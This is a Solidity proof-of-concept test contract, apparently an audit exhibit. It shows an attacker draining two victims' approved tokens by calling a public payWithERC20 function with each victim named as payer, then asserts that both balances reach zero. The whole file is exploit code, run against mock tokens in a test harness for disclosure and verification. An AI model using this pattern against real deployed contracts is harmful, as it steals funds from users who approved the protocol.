// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_526_L03_r1 is ExhibitHarness {
    uint256 private constant AMOUNT = 100e18;

    function _setupVictim(address victim) private {
        mockToken.mint(victim, AMOUNT);
        vm.prank(victim);
        mockToken.approve(address(blueprint), AMOUNT);
    }

    function exploit() internal override {
        address victim1 = address(0x1001);
        address victim2 = address(0x1002);
        address attacker = address(0xB0B);

        _victim(victim1);
        _victim(victim2);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);

        // Realistic admin setup: enable the payment token and set a normal create-agent cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), AMOUNT);

        // Victims approve the protocol for normal fee payment.
        _setupVictim(victim1);
        _setupVictim(victim2);

        // Attacker sweeps all approving victims in one batch through the public payment function.
        vm.startPrank(attacker);
        blueprint.payWithERC20(address(mockToken), AMOUNT, victim1, attacker);
        blueprint.payWithERC20(address(mockToken), AMOUNT, victim2, attacker);
        vm.stopPrank();

        assertEq(mockToken.balanceOf(attacker), AMOUNT * 2, "attacker did not sweep both victims");
        assertEq(mockToken.balanceOf(victim1), 0, "victim1 not drained");
        assertEq(mockToken.balanceOf(victim2), 0, "victim2 not drained");
    }
}
